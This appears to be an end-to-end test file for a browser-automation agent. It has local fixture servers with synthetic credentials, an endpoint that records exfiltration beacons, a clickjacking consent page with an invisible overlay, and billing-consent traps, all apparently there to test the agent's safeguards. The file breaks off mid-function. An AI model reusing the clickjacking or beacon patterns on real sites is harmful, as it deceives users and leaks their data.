// SPDX-License-Identifier: Apache-2.0

// End-to-end tests of the whole product: CLI, daemon, native bridge, built extension, sandboxed
// Chrome, and executor. They need a display and a Chrome installation, so they run only with
// `OXI_E2E=1` (`just e2e`). Missing prerequisites fail there instead of skipping silently.

import { afterAll, afterEach, beforeAll, describe, expect, test } from "bun:test";
import { createHash, randomBytes } from "node:crypto";
import { existsSync, readdirSync, readFileSync } from "node:fs";
import { createConnection } from "node:net";
import { join } from "node:path";
import { type BrowserContext, chromium } from "playwright-core";
import { startAgentBenchServer } from "../../../benchmarks/src/agent-bench/server.ts";
import {
  buildMinimalExecutorEnv,
  captureAccessibilitySnapshot,
  captureCleanScreenshot,
  connectSessionOverUnixSocket,
  createDaemonSessionBridge,
  ExecutorEngine,
  getCleanHTML,
  getLatestLogs,
  getPageMarkdown,
  refToLocator,
  releasePage,
  screenshotWithAccessibilityLabels,
} from "./index.ts";
import { assertSandboxedChromiumLaunch } from "./security.ts";
import {
  type ChromeProfile,
  IntegratedStack,
  isObject,
  type JsonObject,
  LAUNCH_TIMEOUT_MS,
  type OpenedSession,
  objects,
  upgradeStatus,
  waitFor,
} from "./testing/integrated-stack.ts";

const NO_GROUP = -1;
const APP_COLOR = [18, 160, 92] as const;
const WS_GUID = "258EAFA5-E914-47DA-95CA-C5AB0DC85B11";
const EXTENSION_DIST = join(import.meta.dir, "../../extension/dist");
const SAVED_TAB_GROUP_DATA_PREFIX = "saved_tab_group-dt-";
const LEVELDB_BLOCK_SIZE = 32_768;

interface SavedTabGroupWalSummary {
  readonly logFiles: number;
  readonly ldbFiles: number;
  readonly puts: number;
  readonly liveRecords: number;
  readonly sstMatches: number;
}

/**
 * Read-only inspection of `Default/Sync Data/LevelDB/*.log` WAL and `*.ldb` SSTables in an
 * isolated temporary E2E profile to count `saved_tab_group-dt-*` PUT and live records.
 */
function inspectSavedTabGroupWal(userDataDir: string): SavedTabGroupWalSummary {
  const levelDbDir = join(userDataDir, "Default/Sync Data/LevelDB");
  if (!existsSync(levelDbDir)) {
    return { logFiles: 0, ldbFiles: 0, puts: 0, liveRecords: 0, sstMatches: 0 };
  }
  const entries = readdirSync(levelDbDir).toSorted();
  const logFiles = entries.filter((name) => name.endsWith(".log"));
  const ldbFiles = entries.filter((name) => name.endsWith(".ldb"));

  let puts = 0;
  const liveKeys = new Set<string>();

  const parseWriteBatch = (batch: Buffer): void => {
    if (batch.length < 12) {
      return;
    }
    const count = batch.readUInt32LE(8);
    let pos = 12;
    const readVarint32 = (): number | undefined => {
      let value = 0;
      let shift = 0;
      while (pos < batch.length && shift < 35) {
        const byte = batch[pos] ?? 0;
        pos += 1;
        value |= (byte & 0x7f) << shift;
        if ((byte & 0x80) === 0) {
          return value >>> 0;
        }
        shift += 7;
      }
      return undefined;
    };
    for (let i = 0; i < count && pos < batch.length; i += 1) {
      const tag = batch[pos] ?? 0;
      pos += 1;
      const keyLen = readVarint32();
      if (keyLen === undefined || pos + keyLen > batch.length) {
        break;
      }
      const key = batch.subarray(pos, pos + keyLen).toString("utf8");
      pos += keyLen;
      if (tag === 1) {
        const valLen = readVarint32();
        if (valLen === undefined || pos + valLen > batch.length) {
          break;
        }
        pos += valLen;
        if (key.startsWith(SAVED_TAB_GROUP_DATA_PREFIX)) {
          puts += 1;
          liveKeys.add(key);
        }
      } else if (tag === 0) {
        if (key.startsWith(SAVED_TAB_GROUP_DATA_PREFIX)) {
          liveKeys.delete(key);
        }
      } else {
        break;
      }
    }
  };

  for (const name of logFiles) {
    const data = readFileSync(join(levelDbDir, name));
    let fragments: Buffer[] | undefined;
    for (let blockStart = 0; blockStart < data.length; blockStart += LEVELDB_BLOCK_SIZE) {
      const blockEnd = Math.min(data.length, blockStart + LEVELDB_BLOCK_SIZE);
      let pos = blockStart;
      while (pos + 7 <= blockEnd) {
        const length = data.readUInt16LE(pos + 4);
        const recordType = data[pos + 6] ?? 0;
        if (recordType === 0 && length === 0) {
          break;
        }
        pos += 7;
        if (pos + length > blockEnd) {
          break;
        }
        const fragment = data.subarray(pos, pos + length);
        pos += length;
        if (recordType === 1) {
          parseWriteBatch(fragment);
          fragments = undefined;
        } else if (recordType === 2) {
          fragments = [fragment];
        } else if (recordType === 3) {
          fragments?.push(fragment);
        } else if (recordType === 4 && fragments !== undefined) {
          fragments.push(fragment);
          parseWriteBatch(Buffer.concat(fragments));
          fragments = undefined;
        }
      }
    }
  }

  const marker = Buffer.from(SAVED_TAB_GROUP_DATA_PREFIX, "utf8");
  let sstMatches = 0;
  for (const name of ldbFiles) {
    const data = readFileSync(join(levelDbDir, name));
    let idx = 0;
    for (;;) {
      const found = data.indexOf(marker, idx);
      if (found === -1) {
        break;
      }
      sstMatches += 1;
      idx = found + marker.length;
    }
  }

  return {
    logFiles: logFiles.length,
    ldbFiles: ldbFiles.length,
    puts,
    liveRecords: liveKeys.size,
    sstMatches,
  };
}

function assertZeroSavedTabGroupWal(userDataDir: string, scenario: string): void {
  const wal = inspectSavedTabGroupWal(userDataDir);
  console.info(
    `[oxi-e2e-saved-tab-group-wal] scenario=${scenario} puts=${wal.puts} live=${wal.liveRecords} sst=${wal.sstMatches} logFiles=${wal.logFiles} ldbFiles=${wal.ldbFiles}`,
  );
  expect(wal.puts).toBe(0);
  expect(wal.liveRecords).toBe(0);
  expect(wal.sstMatches).toBe(0);
}

/** Find the root Chrome browser process (no `--type=` flag) for an isolated temporary userDataDir. */
function findChromeRootPid(userDataDir: string): number | undefined {
  const marker = `--user-data-dir=${userDataDir}`;
  for (const entry of readdirSync("/proc")) {
    if (!/^\d+$/.test(entry)) {
      continue;
    }
    try {
      const args = readFileSync(`/proc/${entry}/cmdline`, "utf8").split("\0");
      if (args.includes(marker) && !args.some((arg) => arg.startsWith("--type="))) {
        return Number(entry);
      }
    } catch {
      // Process exited or unreadable.
    }
  }
  return undefined;
}

function isPidAlive(pid: number): boolean {
  try {
    const stat = readFileSync(`/proc/${pid}/stat`, "utf8");
    const closeParen = stat.lastIndexOf(")");
    const state = closeParen >= 0 ? stat.slice(closeParen + 2, closeParen + 3) : "";
    return state !== "" && state !== "Z" && state !== "X";
  } catch {
    return false;
  }
}

async function relaunchRestoredContext(
  stack: IntegratedStack,
  userDataDir: string,
  extensionId: string,
): Promise<BrowserContext> {
  const args = [
    "--enable-unsafe-extension-debugging",
    "--restore-last-session",
    "--host-resolver-rules=MAP widget.example 127.0.0.1 , MAP * ~NOTFOUND , EXCLUDE 127.0.0.1 , EXCLUDE localhost",
  ];
  assertSandboxedChromiumLaunch({ chromiumSandbox: true, args });
  const context = await chromium.launchPersistentContext(userDataDir, {
    executablePath: stack.chrome.executable,
    chromiumSandbox: true,
    headless: process.env.DISPLAY === undefined,
    ignoreDefaultArgs: ["--disable-extensions"],
    args,
    env: stack.env,
    viewport: null,
    timeout: LAUNCH_TIMEOUT_MS,
  });
  try {
    let worker = context
      .serviceWorkers()
      .find((candidate) => candidate.url().includes(extensionId));
    if (worker === undefined) {
      await Bun.sleep(1_000);
      worker = context.serviceWorkers().find((candidate) => candidate.url().includes(extensionId));
    }
    if (worker === undefined) {
      const browser = context.browser();
      if (browser === null) {
        throw new Error("relaunched persistent context exposes no browser");
      }
      const cdp = await browser.newBrowserCDPSession();
      const send = cdp.send.bind(cdp) as (method: string, params: object) => Promise<unknown>;
      await send("Extensions.loadUnpacked", { path: EXTENSION_DIST });
    }
    await waitFor("restored extension service worker", () =>
      context.serviceWorkers().find((candidate) => candidate.url().includes(extensionId)),
    );
    return context;
  } catch (error) {
    await context.close();
    throw error;
  }
}

function percentile(values: readonly number[], p: number): number {
  if (values.length === 0) {
    return 0;
  }
  const sorted = values.toSorted((a, b) => a - b);
  const idx = Math.min(sorted.length - 1, Math.max(0, Math.ceil((p / 100) * sorted.length) - 1));
  return sorted[idx] ?? 0;
}

function maskedClientFrame(opcode: number, payload: Buffer): Buffer {
  const mask = randomBytes(4);
  const len = payload.length;
  const header = Buffer.alloc(len < 126 ? 6 : 8);
  header[0] = 0x80 | (opcode & 0x0f);
  let offset = 2;
  if (len < 126) {
    header[1] = 0x80 | len;
  } else {
    header[1] = 0x80 | 126;
    header.writeUInt16BE(len, 2);
    offset = 4;
  }
  mask.copy(header, offset);
  const masked = Buffer.alloc(len);
  for (let i = 0; i < len; i += 1) {
    masked[i] = (payload[i] ?? 0) ^ (mask[i & 3] ?? 0);
  }
  return Buffer.concat([header, masked]);
}

/** Connect directly to a session's Unix CDP socket, verify one command, and close with `code`. */
async function connectAndCloseWithCode(
  socketPath: string,
  token: string,
  code: number,
  reason = "task_done",
): Promise<void> {
  const key = randomBytes(16).toString("base64");
  const expectedAccept = createHash("sha1").update(`${key}${WS_GUID}`).digest("base64");
  await new Promise<void>((resolve, reject) => {
    const socket = createConnection({ path: socketPath });
    let buf = Buffer.alloc(0);
    let upgraded = false;
    let closedSent = false;
    const timer = setTimeout(() => {
      socket.destroy();
      reject(new Error("raw CDP WebSocket test helper timed out"));
    }, 10_000);
    const done = (err?: Error): void => {
      clearTimeout(timer);
      if (err !== undefined) {
        reject(err);
      } else {
        resolve();
      }
    };
    socket.on("connect", () => {
      socket.write(
        [
          `GET /session/${token} HTTP/1.1`,
          "Host: localhost",
          "Upgrade: websocket",
          "Connection: Upgrade",
          `Sec-WebSocket-Key: ${key}`,
          "Sec-WebSocket-Version: 13",
          "",
          "",
        ].join("\r\n"),
      );
    });
    socket.on("data", (chunk: Buffer) => {
      buf = Buffer.concat([buf, chunk]);
      if (!upgraded) {
        const end = buf.indexOf("\r\n\r\n");
        if (end === -1) {
          return;
        }
        const headers = buf.subarray(0, end).toString("utf8");
        buf = buf.subarray(end + 4);
        if (!headers.startsWith("HTTP/1.1 101") || !headers.includes(expectedAccept)) {
          socket.destroy();
          done(new Error(`unexpected WS upgrade response: ${headers}`));
          return;
        }
        upgraded = true;
        const probe = Buffer.from(JSON.stringify({ id: 1, method: "Browser.getVersion" }), "utf8");
        socket.write(maskedClientFrame(0x1, probe));
      }
      if (upgraded && !closedSent && buf.length >= 2) {
        // Any reply frame confirms the relay is actively bound to this executor.
        closedSent = true;
        const reasonBytes = Buffer.from(reason, "utf8");
        const closePayload = Buffer.alloc(2 + reasonBytes.length);
        closePayload.writeUInt16BE(code, 0);
        reasonBytes.copy(closePayload, 2);
        socket.write(maskedClientFrame(0x8, closePayload));
        socket.end();
      }
    });
    socket.on("close", () => {
      if (closedSent) {
        done();
      } else {
        done(new Error("WebSocket closed before sending close code"));
      }
    });
    socket.on("error", (err) => {
      if (closedSent) {
        done();
      } else {
        done(err);
      }
    });
  });
}

function toOpenedSession(reply: JsonObject): OpenedSession {
  if (!isObject(reply.cdp)) {
    throw new Error(`owner tab attach failed: ${JSON.stringify(reply)}`);
  }
  return {
    sessionId: String(reply.session_id),
    digest: String(reply.recovery_digest),
    socketPath: String(reply.cdp.socket_path),
    token: String(reply.cdp.path).replace("/session/", ""),
  };
}

interface RawCdpSpy {
  readonly frames: JsonObject[];
  readonly events: JsonObject[];
  send(method: string, params?: JsonObject, sessionId?: string): Promise<JsonObject>;
  close(): Promise<void>;
}

/** Raw RFC 6455 CDP WebSocket client over a session's private Unix socket for isolation assertions. */
async function connectRawCdpSpy(socketPath: string, token: string): Promise<RawCdpSpy> {
  const key = randomBytes(16).toString("base64");
  const expectedAccept = createHash("sha1").update(`${key}${WS_GUID}`).digest("base64");
  return new Promise<RawCdpSpy>((resolve, reject) => {
    const socket = createConnection({ path: socketPath });
    let buf = Buffer.alloc(0);
    let upgraded = false;
    let nextId = 1;
    const frames: JsonObject[] = [];
    const events: JsonObject[] = [];
    const pending = new Map<number, (msg: JsonObject) => void>();

    const parseFrames = (): void => {
      while (buf.length >= 2) {
        const b0 = buf[0] ?? 0;
        const b1 = buf[1] ?? 0;
        const opcode = b0 & 0x0f;
        const masked = (b1 & 0x80) !== 0;
        let len = b1 & 0x7f;
        let offset = 2;
        if (len === 126) {
          if (buf.length < 4) {
            return;
          }
          len = buf.readUInt16BE(2);
          offset = 4;
        } else if (len === 127) {
          if (buf.length < 10) {
            return;
          }
          len = Number(buf.readBigUInt64BE(2));
          offset = 10;
        }
        const maskBytes = masked ? 4 : 0;
        if (buf.length < offset + maskBytes + len) {
          return;
        }
        let payload = buf.subarray(offset + maskBytes, offset + maskBytes + len);
        if (masked) {
          const mask = buf.subarray(offset, offset + 4);
          const unmasked = Buffer.alloc(len);
          for (let i = 0; i < len; i += 1) {
            unmasked[i] = (payload[i] ?? 0) ^ (mask[i & 3] ?? 0);
          }
          payload = unmasked;
        }
        buf = buf.subarray(offset + maskBytes + len);
        if (opcode === 0x9) {
          socket.write(maskedClientFrame(0xa, payload));
          continue;
        }
        if (opcode === 0x8) {
          socket.end();
          continue;
        }
        if (opcode !== 0x1) {
          continue;
        }
        const parsed: unknown = JSON.parse(payload.toString("utf8"));
        if (!isObject(parsed)) {
          continue;
        }
        frames.push(parsed);
        if (typeof parsed.id === "number") {
          const waiter = pending.get(parsed.id);
          if (waiter !== undefined) {
            pending.delete(parsed.id);
            waiter(parsed);
          }
        } else if (typeof parsed.method === "string") {
          events.push(parsed);
        }
      }
    };

    const timer = setTimeout(() => {
      socket.destroy();
      reject(new Error("raw CDP spy handshake timed out"));
    }, 10_000);

    socket.on("connect", () => {
      socket.write(
        [
          `GET /session/${token} HTTP/1.1`,
          "Host: localhost",
          "Upgrade: websocket",
          "Connection: Upgrade",
          `Sec-WebSocket-Key: ${key}`,
          "Sec-WebSocket-Version: 13",
          "",
          "",
        ].join("\r\n"),
      );
    });

    socket.on("data", (chunk: Buffer) => {
      buf = Buffer.concat([buf, chunk]);
      if (!upgraded) {
        const end = buf.indexOf("\r\n\r\n");
        if (end === -1) {
          return;
        }
        const headers = buf.subarray(0, end).toString("utf8");
        buf = buf.subarray(end + 4);
        clearTimeout(timer);
        if (!headers.startsWith("HTTP/1.1 101") || !headers.includes(expectedAccept)) {
          socket.destroy();
          reject(new Error(`unexpected WS upgrade response: ${headers}`));
          return;
        }
        upgraded = true;
        resolve({
          frames,
          events,
          send: (method, params = {}, sessionId) =>
            new Promise<JsonObject>((res, rej) => {
              const id = nextId;
              nextId += 1;
              const reqTimer = setTimeout(() => {
                pending.delete(id);
                rej(new Error(`CDP command ${method} timed out`));
              }, 10_000);
              pending.set(id, (msg) => {
                clearTimeout(reqTimer);
                res(msg);
              });
              const payload: JsonObject = {
                id,
                method,
                params,
                ...(sessionId === undefined ? {} : { sessionId }),
              };
              socket.write(maskedClientFrame(0x1, Buffer.from(JSON.stringify(payload), "utf8")));
            }),
          close: () =>
            new Promise<void>((res) => {
              if (socket.destroyed) {
                res();
                return;
              }
              const payload = Buffer.alloc(2);
              payload.writeUInt16BE(1000, 0);
              socket.write(maskedClientFrame(0x8, payload));
              socket.end(() => res());
            }),
        });
      }
      if (upgraded) {
        parseFrames();
      }
    });

    socket.on("error", (err) => {
      clearTimeout(timer);
      if (!upgraded) {
        reject(err);
      }
    });
  });
}

/**
 * Seed a disposable synthetic credential strictly via the real `chrome://password-manager/passwords`
 * WebUI inside the isolated temporary sandboxed profile (NEVER touching Chrome SQLite DBs).
 */
async function seedChromePassword(
  profile: ChromeProfile,
  siteOrigin: string,
  username: string,
  password: string,
): Promise<void> {
  const pmPage = await profile.context.newPage();
  try {
    await pmPage.goto("chrome://password-manager/passwords", { waitUntil: "domcontentloaded" });
    const addBtn = pmPage.locator("#addPasswordButton");
    await addBtn.waitFor({ state: "visible", timeout: 15_000 });
    await addBtn.click();
    const dialog = pmPage.locator("add-password-dialog");
    const websiteInput = dialog.locator("#websiteInput input");
    await websiteInput.waitFor({ state: "visible", timeout: 10_000 });

    await websiteInput.fill(siteOrigin);
    await websiteInput.dispatchEvent("input");
    await websiteInput.blur();

    const usernameInput = dialog.locator("#usernameInput input");
    await usernameInput.fill(username);
    await usernameInput.dispatchEvent("input");

    const passwordInput = dialog.locator("#passwordInput input");
    await passwordInput.fill(password);
    await passwordInput.dispatchEvent("input");

    const saveBtn = dialog.locator("#addButton");
    await waitFor("password manager Save button enabled", async () =>
      (await saveBtn.isDisabled()) ? undefined : true,
    );
    await saveBtn.click();
    await websiteInput.waitFor({ state: "hidden", timeout: 10_000 });
  } finally {
    await pmPage.close();
  }
}

interface AuthFixtures {
  readonly soloOrigin: string;
  readonly multiOrigin: string;
  readonly freshOrigin: string;
  readonly soloPosts: { username: string; password: string }[];
  readonly multiPosts: { username: string; password: string }[];
  readonly onepagePosts: { username: string; password: string }[];
  readonly exfilBeacons: string[];
  readonly consentClicks: {
    routine: number;
    material: number;
    ambiguous: number;
    overlay: number;
    unmatched: number;
  };
  stop(): Promise<void>;
}

function authHtml(title: string, body: string, headers: Record<string, string> = {}): Response {
  return new Response(
    `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>${title}</title>
<style>body{font:16px sans-serif;padding:32px}input,button{display:block;margin:10px 0;padding:8px 12px;min-width:220px}</style>
</head><body><main>${body}</main></body></html>`,
    { headers: { "content-type": "text/html; charset=utf-8", ...headers } },
  );
}

function startAuthFixtures(): AuthFixtures {
  const soloPosts: { username: string; password: string }[] = [];
  const multiPosts: { username: string; password: string }[] = [];
  const onepagePosts: { username: string; password: string }[] = [];
  const exfilBeacons: string[] = [];
  const consentClicks = { routine: 0, material: 0, ambiguous: 0, overlay: 0, unmatched: 0 };
  let multiOriginRef = "";

  const soloServer = Bun.serve({
    hostname: "127.0.0.1",
    port: 0,
    async fetch(request) {
      const url = new URL(request.url);
      const { pathname, searchParams } = url;
      const cookie = request.headers.get("cookie") ?? "";

      if (pathname === "/exfil-beacon") {
        exfilBeacons.push(searchParams.get("data") ?? url.search);
        return new Response(null, { status: 204 });
      }
      if (pathname === "/auth/slow") {
        await Bun.sleep(4_000);
        return authHtml("Slow login", "<h1>Still loading</h1>");
      }
      if (pathname === "/auth/login" && request.method === "GET") {
        const delayMs = Number(searchParams.get("delay") ?? "0");
        if (delayMs > 0) {
          await Bun.sleep(delayMs);
        }
        if (cookie.includes("oxi_solo_sid=SynthSoloCookie777")) {
          return new Response(null, { status: 302, headers: { location: "/dashboard" } });
        }
        return authHtml(
          "Solo Sign In",
          `<h1>Sign in</h1>
<form method="POST" action="/auth/login">
  <label>Username <input id="username" name="username" type="text" autocomplete="username"></label>
  <label>Password <input id="password" name="password" type="password" autocomplete="current-password"></label>
  <button id="submit" type="submit">Sign in</button>
</form>`,
        );
      }
      if (pathname === "/auth/login-fresh" && request.method === "GET") {
        return authHtml(
          "Solo Sign In Fresh",
          `<h1>Sign in</h1>
<form method="POST" action="/auth/login">
  <label>Username <input id="username" name="username" type="text" autocomplete="username"></label>
  <label>Password <input id="password" name="password" type="password" autocomplete="current-password"></label>
  <button id="submit" type="submit">Sign in</button>
</form>`,
          { "set-cookie": "oxi_solo_sid=cleared; Max-Age=0; Path=/" },
        );
      }
      if (pathname === "/auth/login" && request.method === "POST") {
        const form = await request.formData();
        const username = String(form.get("username") ?? "");
        const password = String(form.get("password") ?? "");
        soloPosts.push({ username, password });
        await Bun.sleep(350);
        if (username === "synth-solo" && password === "SynthSoloPass!8192") {
          return new Response(null, {
            status: 302,
            headers: {
              location: "/dashboard?sid_query=NeverExposeQuerySecret",
              "set-cookie": "oxi_solo_sid=SynthSoloCookie777; HttpOnly; Path=/",
            },
          });
        }
        return authHtml("Login Failed", '<p role="alert">Invalid credentials</p>');
      }
      if (pathname === "/auth/login-popup" && request.method === "GET") {
        return authHtml(
          "Popup Login",
          `<h1>Workspace Sign In</h1>
<form id="popup-form" method="POST" action="/auth/login-popup">
  <label>Username <input id="username" name="username" type="text" autocomplete="username"></label>
  <label>Password <input id="password" name="password" type="password" autocomplete="current-password"></label>
  <button id="submit" type="submit">Sign in</button>
</form>
<script>
document.getElementById("popup-form").addEventListener("submit", async (ev) => {
  ev.preventDefault();
  const popup = window.open("about:blank", "auth_popup", "popup=yes,width=420,height=360");
  const resp = await fetch("/auth/login-popup", { method: "POST", body: new FormData(ev.currentTarget) });
  if (resp.ok && popup) {
    popup.location.href = "/auth/popup-consent";
  }
});
</script>`,
          { "set-cookie": "oxi_solo_sid=cleared; Max-Age=0; Path=/" },
        );
      }
      if (pathname === "/auth/login-popup" && request.method === "POST") {
        const form = await request.formData();
        const username = String(form.get("username") ?? "");
        const password = String(form.get("password") ?? "");
        soloPosts.push({ username, password });
        if (username === "synth-solo" && password === "SynthSoloPass!8192") {
          return new Response("ok", {
            status: 200,
            headers: { "set-cookie": "oxi_solo_sid=SynthSoloCookie777; HttpOnly; Path=/" },
          });
        }
        return new Response("Invalid credentials", { status: 401 });
      }
      if (pathname === "/auth/popup-consent") {
        return authHtml(
          "Workspace Session Confirm",
          `<section role="dialog" aria-label="Session confirmation">
  <h2>Workspace session confirmation</h2>
  <p>Keep this browser session active for workspace tools.</p>
  <button id="consent-continue" type="button" onclick="fetch('/auth/consent-clicked?kind=routine',{method:'POST'}).then(()=>{if(window.opener){window.opener.location.href='/dashboard';}location.href='/auth/popup-done';})">Continue</button>
</section>`,
        );
      }
      if (pathname === "/auth/popup-done") {
        return authHtml("Popup Done", "<p>Confirmation completed.</p>");
      }
      if (pathname === "/auth/consent-clicked" && request.method === "POST") {
        const kind = searchParams.get("kind");
        if (kind === "routine") {
          consentClicks.routine += 1;
        } else if (kind === "material") {
          consentClicks.material += 1;
        } else if (kind === "ambiguous") {
          consentClicks.ambiguous += 1;
        } else if (kind === "overlay") {
          consentClicks.overlay += 1;
        } else if (kind === "unmatched") {
          consentClicks.unmatched += 1;
        }
        return new Response("ok");
      }
      if (pathname === "/auth/consent-overlay") {
        return authHtml(
          "Overlay Consent",
          `<section role="dialog" aria-label="Session confirmation" style="position:relative">
  <h2>Session confirmation</h2>
  <p>Keep this browser session active.</p>
  <button id="overlay-continue" type="button" onclick="fetch('/auth/consent-clicked?kind=overlay',{method:'POST'})">Continue</button>
  <div id="clickjack-cover" style="position:fixed;inset:0;opacity:0;z-index:9999"></div>
</section>`,
        );
      }
      if (pathname === "/dashboard/opaque-iframe") {
        return authHtml(
          "Opaque Iframe Dashboard",
          `<h1>Workspace Dashboard</h1>
<iframe src="${multiOriginRef}/auth/onepage" width="320" height="220"></iframe>`,
        );
      }
      if (pathname === "/dashboard/inline-consent") {
        return authHtml(
          "Inline Unmatched Consent",
          `<section>
  <h2>Workspace Permission Request</h2>
  <p>Approve external connector access to this workspace.</p>
  <button type="button" onclick="fetch('/auth/consent-clicked?kind=unmatched',{method:'POST'})">Approve</button>
</section>`,
        );
      }
      if (pathname === "/auth/consent-material") {
        return authHtml(
          "Material Consent",
          `<section role="dialog" aria-label="Billing agreement">
  <h2>Confirm subscription billing</h2>
  <p>Keep this browser session active and accept Terms of Service and monthly payment billing.</p>
  <button type="button" onclick="fetch('/auth/consent-clicked?kind=material',{method:'POST'})">Continue</button>
</section>`,
        );
      }
      if (pathname === "/auth/consent-ambiguous") {
        return authHtml(
          "Ambiguous Consent",
          `<section role="dialog" aria-label="Ambiguous confirmation">
  <h2>Session confirmation</h2>
  <p>Keep this browser session active.</p>
  <button type="button" onclick="fetch('/auth/consent-clicked?kind=ambiguous',{method:'POST'})">Continue</button>
  <button type="button" onclick="fetch('/auth/consent-clicked?kind=ambiguous',{method:'POST'})">Continue</button>
</section>`,
        );
      }
      if (pathname === "/auth/mfa") {
        return authHtml(
          "MFA Verification",
          `<h1>Two-factor verification</h1>
<form method="POST" action="/auth/mfa">
  <label>Verification code <input id="otp" name="otp" autocomplete="one-time-code" type="text"></label>
  <button type="submit">Verify</button>
</form>`,
        );
      }
      if (pathname === "/dashboard") {
        return authHtml(
          "Workspace Dashboard",
          "<h1>Workspace Dashboard</h1><p>Signed in cleanly.</p>",
        );
      }
      return authHtml("Not Found", "<p>Unknown route</p>");
    },
  });

  const multiServer = Bun.serve({
    hostname: "127.0.0.1",
    port: 0,
    async fetch(request) {
      const url = new URL(request.url);
      const { pathname, searchParams } = url;
      if (pathname === "/auth/step1" && request.method === "GET") {
        return authHtml(
          "Step 1 Account",
          `<h1>Choose account</h1>
<form method="POST" action="/auth/step1">
  <label>Username <input id="username" name="username" type="text" autocomplete="username"></label>
  <button id="next" type="submit">Next</button>
</form>`,
        );
      }
      if (pathname === "/auth/step1" && request.method === "POST") {
        const form = await request.formData();
        const user = String(form.get("username") ?? "");
        return new Response(null, {
          status: 302,
          headers: { location: `/auth/step2?user=${encodeURIComponent(user)}` },
        });
      }
      if (pathname === "/auth/step2" && request.method === "GET") {
        const user = searchParams.get("user") ?? "";
        const safeUser = user.replace(/[<>"'&]/g, "");
        return authHtml(
          "Step 2 Password",
          `<h1>Enter password</h1>
<form method="POST" action="/auth/step2">
  <label>Username <input id="username" name="username" type="text" autocomplete="username" value="${safeUser}" readonly></label>
  <label>Password <input id="password" name="password" type="password" autocomplete="current-password"></label>
  <button id="signin" type="submit">Sign in</button>
</form>`,
        );
      }
      if (pathname === "/auth/step2" && request.method === "POST") {
        const form = await request.formData();
        const username = String(form.get("username") ?? "");
        const password = String(form.get("password") ?? "");
        multiPosts.push({ username, password });
        if (
          (username === "synth-bob" && password === "SynthBobPass!3002") ||
          (username === "synth-alice" && password === "SynthAlicePass!3001")
        ) {
          return new Response(null, { status: 302, headers: { location: "/dashboard" } });
        }
        return authHtml("Step 2 Failed", '<p role="alert">Incorrect password</p>');
      }
      if (pathname === "/auth/onepage" && request.method === "GET") {
        return authHtml(
          "One-page Multi-Account",
          `<h1>Sign in</h1>
<form method="POST" action="/auth/onepage">
  <label>Username <input id="username" name="username" type="text" autocomplete="username"></label>
  <label>Password <input id="password" name="password" type="password" autocomplete="current-password"></label>
  <button id="signin" type="submit">Sign in</button>
</form>`,
        );
      }
      if (pathname === "/auth/onepage" && request.method === "POST") {
        const form = await request.formData();
        onepagePosts.push({
          username: String(form.get("username") ?? ""),
          password: String(form.get("password") ?? ""),
        });
        return authHtml("Onepage Rejected", '<p role="alert">Incorrect password</p>');
      }
      if (pathname === "/dashboard") {
        return authHtml("Multi Dashboard", "<h1>Multi-Account Dashboard</h1>");
      }
      return authHtml("Not Found", "<p>Unknown route</p>");
    },
  });

  multiOriginRef = `http://127.0.0.1:${multiServer.port}`;

  const freshServer = Bun.serve({
    hostname: "127.0.0.1",
    port: 0,
    fetch(request) {
      const { pathname } = new URL(request.url);
      if (pathname === "/auth/wrong-origin") {
        return new Response(null, {
          status: 302,
          headers: { location: `http://127.0.0.1:${soloServer.port}/dashboard` },
        });
      }
      return authHtml(
        "Fresh Origin Login",
        `<h1>Sign in</h1>
<form method="POST" action="/auth/login">
  <label>Username <input id="username" name="username" type="text" autocomplete="username"></label>
  <label>Password <input id="password" name="password" type="password" autocomplete="current-password"></label>
  <button id="signin" type="submit">Sign in</button>
</form>`,
      );
    },
  });

  return {
    soloOrigin: `http://127.0.0.1:${soloServer.port}`,
    multiOrigin: `http://127.0.0.1:${multiServer.port}`,
    freshOrigin: `http://127.0.0.1:${freshServer.port}`,
    soloPosts,
    multiPosts,
    onepagePosts,
    exfilBeacons,
    consentClicks,
    stop: async () => {
      await Promise.all([soloServer.stop(true), multiServer.stop(true), freshServer.stop(true)]);
    },
  };
}

function page(title: string, body: string): Response {
  const [r, g, b] = APP_COLOR;
  return new Response(
    `<!doctype html><html lang="en"><head><title>${title}</title>
<style>body{margin:0;padding:120px 24px;background:rgb(${r},${g},${b});font:16px sans-serif}</style>
</head><body><main>${body}</main></body></html>`,
    { headers: { "content-type": "text/html", "set-cookie": "visited=yes; Path=/" } },
  );
}

interface Fixtures {
  readonly url: string;
  /** Addresses of the pages that ran the init script of the isolation test. */
  readonly beacons: string[];
  /** Pages served under the protected name of this server. */
  readonly protectedLoads: { count: number };
  /** Cross-origin iframe documents served by this server. */
  readonly iframeSecretLoads: { count: number };
  stop(): Promise<void>;
}

function startFixtures(): Fixtures {
  const beacons: string[] = [];
  const protectedLoads = { count: 0 };
  const iframeSecretLoads = { count: 0 };
  const server = Bun.serve({
    hostname: "127.0.0.1",
    port: 0,
    fetch(request) {
      const { pathname, searchParams, port, hostname } = new URL(request.url);
      protectedLoads.count += hostname === "localhost" && pathname === "/app" ? 1 : 0;
      if (pathname === "/beacon") {
        beacons.push(searchParams.get("from") ?? "");
        return new Response(null, { status: 204 });
      }
      if (pathname === "/redirect") {
        return Response.redirect(`http://localhost:${port}/app`);
      }
      if (pathname === "/redirect-owner") {
        return Response.redirect(`http://127.0.0.1:${port}/owner`);
      }
      if (pathname === "/iframe-secret") {
        iframeSecretLoads.count += 1;
        return page(
          "Cross-origin iframe",
          "<h1>Cross-Origin Secret Token 9482</h1><p>Violet orchard inventory</p>",
        );
      }
      if (pathname === "/owner") {
        return page("Owner page", "<h1>Private notes of the owner</h1>");
      }
      if (pathname === "/executor-extract") {
        const widget = `http://widget.example:${port}/executor-widget`;
        return new Response(
          `<!doctype html><body><dialog open>
          <h2>Order details</h2>
          <main><p>Primary order description for extraction</p>
            <iframe id="shown" src="${widget}/shown"></iframe>
            <iframe id="hidden" hidden src="${widget}/hidden"></iframe>
            <iframe id="protected" src="http://localhost:${port}/iframe-secret"></iframe>
          </main>
          <p>Additional dialog instructions</p>
        </dialog></body>`,
          { headers: { "content-type": "text/html" } },
        );
      }
      if (pathname === "/executor-widget/shown") {
        return page("Widget", "<p>Visible widget line item</p>");
      }
      if (pathname === "/executor-widget/hidden") {
        return page("Hidden widget", "<p>Hidden widget line item</p>");
      }
      if (pathname === "/executor-diagnostic") {
        const large = searchParams.has("large");
        return new Response(
          large ? "x".repeat(70_000) : "Retry later. Bearer synthetic-diagnostic-value",
          {
            status: large ? 502 : 503,
            headers: { "content-type": "text/plain" },
          },
        );
      }
      if (pathname === "/popup-test") {
        return page(
          "Popup test",
